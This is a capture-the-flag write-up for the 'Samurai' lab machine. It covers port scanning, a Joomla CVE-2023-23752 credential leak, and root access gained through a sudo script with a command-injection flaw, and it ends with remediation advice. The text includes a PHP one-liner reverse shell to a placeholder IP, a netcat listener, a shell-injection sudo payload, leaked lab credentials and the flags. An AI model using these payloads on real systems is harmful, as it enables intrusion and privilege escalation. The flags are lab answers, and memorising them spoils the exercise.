# Lab Report: Samurai (Easy) - Hack Smarter

![banner1](screenshots/banner1.png)

## 📝 Executive Summary
**Target Name:** Samurai  
**Difficulty:** Easy  
**Operating System:** Linux (Ubuntu)  
**Objective:** Gain initial access via a web-based vulnerability and escalate privileges to the root user.

This report documents the end-to-end compromise of the Samurai machine, moving from unauthenticated information disclosure to full system control.

---

## 🔍 Phase 1: Enumeration

### 1.1 Network Scanning
Initial discovery was performed using **RustScan** for speed, followed by **Nmap** for service version detection.

```bash
# High-speed port discovery
rustscan -b 500 -a samurai.hsm --top -- -sC -sV -Pn

# Targeted Nmap scan
nmap -sV -vv 10.1.62.15
```

![screenshot-2026-04-27_00-31-13](screenshots/screenshot-2026-04-27_00-31-13.png)

**Results:**
- **Port 22/TCP:** OpenSSH 8.9p1
- **Port 80/TCP:** Apache HTTPD 2.4.52

### 1.2 Web Reconnaissance
Exploring the web application revealed a static-looking page. Directory brute-forcing with **Gobuster** was employed to find hidden endpoints.

```bash
gobuster dir -u http://samurai.hsm -w /usr/share/seclists/Discovery/Web-Content/common.txt --exclude-length 3185
```

![screenshot-2026-04-27_01-20-31](screenshots/screenshot-2026-04-27_01-20-31.png)

The scan identified an `/administrator` panel, indicating a CMS-backed site.

---

## 🔓 Phase 2: Exploitation & Initial Foothold

### 2.1 CMS Analysis & CVE-2023-23752
Using **JoomScan**, the target was identified as **Joomla 4.2.5**. This version is famously vulnerable to **CVE-2023-23752**, an unauthenticated information disclosure flaw in the Web Services API.

![screenshot-2026-04-27_02-15-17](screenshots/screenshot-2026-04-27_02-15-17.png)

### 2.2 Information Disclosure
I utilized a Ruby-based exploit script to automate the extraction of sensitive data from the API endpoints.

```bash
ruby joomlaXploit.rb http://samurai.hsm
```

![screenshot-2026-04-27_03-10-16](screenshots/screenshot-2026-04-27_03-10-16.png)
![screenshot-2026-04-27_03-25-21](screenshots/screenshot-2026-04-27_03-25-21.png)

**Leaked Credentials:**
- **User:** `joomla425`
- **Password:** `Pa847word987@Joomla456`

### 2.3 Gaining Administrative Access
Using the leaked credentials, I successfully authenticated as the user **Miyamoto** on the Joomla `/administrator` dashboard.

![screenshot-2026-04-27_03-28-03](screenshots/screenshot-2026-04-27_03-28-03.png)

### 2.4 Reverse Shell via Template Injection
To transition from the web panel to a system shell, I performed a **Template Injection**:
1. Navigated to **System > Site Templates**.
2. Edited the **Cassiopeia** template's `error.php` file.
3. Injected a PHP one-liner reverse shell.

```php
<?php exec("/bin/bash -c 'bash -i >& /dev/tcp/YOUR_VPN_IP/4444 0>&1'"); ?>
```

![screenshot-2026-04-27_04-23-46](screenshots/screenshot-2026-04-27_04-23-46.png)

After starting a local listener (`nc -lvnp 4444`) and triggering the script via `http://samurai.hsm`, I established a foothold as `www-data`.

---

## 🚀 Phase 3: Privilege Escalation

### 3.1 Local Enumeration
A check for sudo permissions (`sudo -l`) revealed a critical misconfiguration:

![screenshot-2026-04-27_05-40-42](screenshots/screenshot-2026-04-27_05-40-42.png)

The current user could execute a custom script `/opt/backup/DbMaria` as **root** without a password.

### 3.2 Command Injection to Root
The `/opt/backup/DbMaria` script was found to be vulnerable to command injection. By appending a semicolon followed by a shell command, I was able to break out of the script's intended logic and execute a privileged bash shell.

```bash
sudo /opt/backup/DbMaria '; /bin/bash -p #'
```

![screenshot-2026-04-27_05-52-09](screenshots/screenshot-2026-04-27_05-52-09.png)

---

## 🚩 Final Flags & Summary

The compromise was completed by capturing both the User and Root flags.

![screenshot-2026-04-27_05-55-42](screenshots/screenshot-2026-04-27_05-55-42.png)

- **User Flag:** `flag{Tachi_794–1185}`
- **Root Flag:** `flag{Katana_1603–1868}`

![Samurai_Cert](screenshots/Samurai_Cert.jpg)

---

## 🛡️ Remediation Recommendations

1. **Update Joomla:** Immediately patch the CMS to version 4.2.8 or higher to resolve CVE-2023-23752 and secure the API endpoints.
2. **Harden Sudoers Policy:** Remove the `NOPASSWD` entry for the `/opt/backup/DbMaria` script. Standard users should not have passwordless execution rights to administrative backup tools.
3. **Secure Custom Scripts:** Rewrite the `DbMaria` script to use parameterized calls or absolute paths for all internal commands, ensuring no user-supplied arguments can be interpreted as shell commands (Input Sanitization).

---
*Report Author: Mr.DCT | Deep Code Thinking*
